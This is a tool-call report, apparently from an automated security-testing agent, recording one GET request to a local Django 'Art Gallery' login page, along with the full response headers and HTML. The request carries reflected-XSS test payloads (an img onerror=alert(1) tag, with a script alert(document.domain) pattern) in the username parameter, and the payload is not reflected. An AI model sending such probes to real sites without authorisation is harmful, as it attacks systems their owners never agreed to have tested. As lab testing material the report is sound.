# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-1
- **Identifier**: login_xss_get_img_tag
- **Call ID**: 3ELKPNRcdSXe1TrFZfBZZnB6pHI

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: <img
method: GET
query-params: username="><img src=x onerror=alert(1)>&password=test
redirect-times: 3
regexp-match: <img src=x onerror=alert\(1\)>|<script>alert\(document\.domain\)</script>|Content-Security-Policy|X-XSS-Protection
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32790/accounts/login
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32790/accounts/login)
[info] redirect #1 [301] -> /accounts/login/?username=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E&password=test
[info] request packet (368 bytes):
GET /accounts/login/?username=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E&password=test HTTP/1.1
Host: 127.0.0.1:32790
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: //127.0.0.1:32790/accounts/login?username=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E&password=test


[info] remote 127.0.0.1:32790 is open
[info] dns: 100ns, connect: 192.368µs, server: 2.762197ms, total: 3.963985ms
[info] response: HTTP/1.1 200 OK (body size: 2370)
[info] request packet [size:368] saved to /home/djx/yakit-projects/temp/http-request-3817661725.txt
[info] response packet [size:2803] saved to /home/djx/yakit-projects/temp/http-response-1201202312.txt
[info] 1 redirects recorded, saved to /home/djx/yakit-projects/temp/http-redirect-logs-1461799291.txt
[info] response packet (2803 bytes):
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 07:13:05 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  csrftoken=m0KQ4P7AtNvwrZGm5NPUVR26p7TXx3VI; expires=Thu, 27 May 2027 07:13:05 GMT; Max-Age=31449600; Path=/; SameSite=Lax
Content-Length: 2370

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login</title>
    <!-- Bootstrap CSS -->
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <style>
        input {
          width: 100%;
        }
        .gallery {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 20px;
            margin-top: 20px;
        }
        .gallery-item {
            border: 1px solid #ccc;
            padding: 10px;
            text-align: center;
        }
        .gallery-item img {
            max-width: 100%;
            height: auto;
        }
    </style>
    
    
</head>
<body>
        
    

<nav class="navbar navbar-dark bg-dark">
    <a class="navbar-brand" href="#">Art Gallery</a>
    <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarsExample01" aria-controls="navbarsExample01" aria-expanded="false" aria-label="Toggle navigation">
    <span class="navbar-toggler-icon"></span>
    </button>
</nav>

<div class="container mt-5">
    <div class="row justify-content-center">
        <div class="col-md-6">
            <h2 class="mb-4 text-center">Login</h2>
            <form method="post" class="needs-validation" novalidate>
                <input type="hidden" name="csrfmiddlewaretoken" value="8cOtcrtLsbcx0osJRRcO7NqecdnsAfSDk2o966qbLOxThdYVMuRySuiara6fX8Db">
                <div class="form-group">
                    <label for="id_username">Email:</label>
                    <input type="text" name="username" autofocus autocapitalize="none" autocomplete="username" maxlength="150" required id="id_username">
                </div>
                <div class="form-group">
                    <label for="id_password">Password:</label>
                    <input type="password" name="password" autocomplete="current-password" required id="id_password">
                </div>
                <button type="submit" class="btn btn-primary btn-block">Login</button>
            </form>
        </div>
    </div>
</div>



    <!-- Bootstrap JS and dependencies -->
    <script src="/static/js/jquery-3.5.1.slim.min.js"></script>
    <script src="/static/js/popper.min.js"></script>
    <script src="/static/js/bootstrap.min.js"></script>
</body>
</html>

[info] searching keyword pattern: <img
[info] searching regexp pattern: <img src=x onerror=alert\(1\)>|<script>alert\(document\.domain\)</script>|Content-Security-Policy|X-XSS-Protection
``````````

## STDERR

(empty)
